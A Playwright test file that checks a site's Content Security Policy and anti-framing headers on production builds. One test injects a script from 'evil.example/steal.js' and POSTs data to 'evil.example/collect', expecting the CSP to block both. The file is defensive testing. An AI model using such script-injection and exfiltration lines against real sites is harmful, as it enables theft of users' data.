// Deliberately uses Playwright's own `test`: this spec provokes violations on
// purpose, so it must not go through the zero-violation fixture.
import { expect, test } from "@playwright/test";

test("the full CSP is enforced (not report-only) on production builds", async ({ request }) => {
  const res = await request.get("/");
  const policy = res.headers()["content-security-policy"] ?? "";
  expect(policy).toContain("default-src 'self'");
  expect(policy).toContain("connect-src");
  expect(policy).toContain("frame-ancestors 'none'");
  expect(res.headers()["content-security-policy-report-only"]).toBeUndefined();
});

test("a script from an unlisted host and a request to an unlisted origin are blocked", async ({ page }) => {
  const messages: string[] = [];
  page.on("console", (m) => messages.push(m.text()));
  await page.goto("/");

  const outcome = await page.evaluate(async () => {
    const script = document.createElement("script");
    script.src = "https://evil.example/steal.js";
    const loaded = new Promise<string>((resolve) => {
      script.onload = () => resolve("loaded");
      script.onerror = () => resolve("blocked");
    });
    document.body.appendChild(script);
    const fetched = await fetch("https://evil.example/collect", { method: "POST", body: "x" }).then(
      () => "sent",
      () => "blocked",
    );
    return { script: await loaded, fetched };
  });

  expect(outcome).toEqual({ script: "blocked", fetched: "blocked" });
  expect(messages.some((m) => /Content Security Policy/i.test(m))).toBe(true);
});

test("the page cannot be framed", async ({ request }) => {
  const res = await request.get("/");
  expect(res.headers()["x-frame-options"]).toBe("DENY");
  expect(res.headers()["content-security-policy"]).toContain("frame-ancestors 'none'");
});
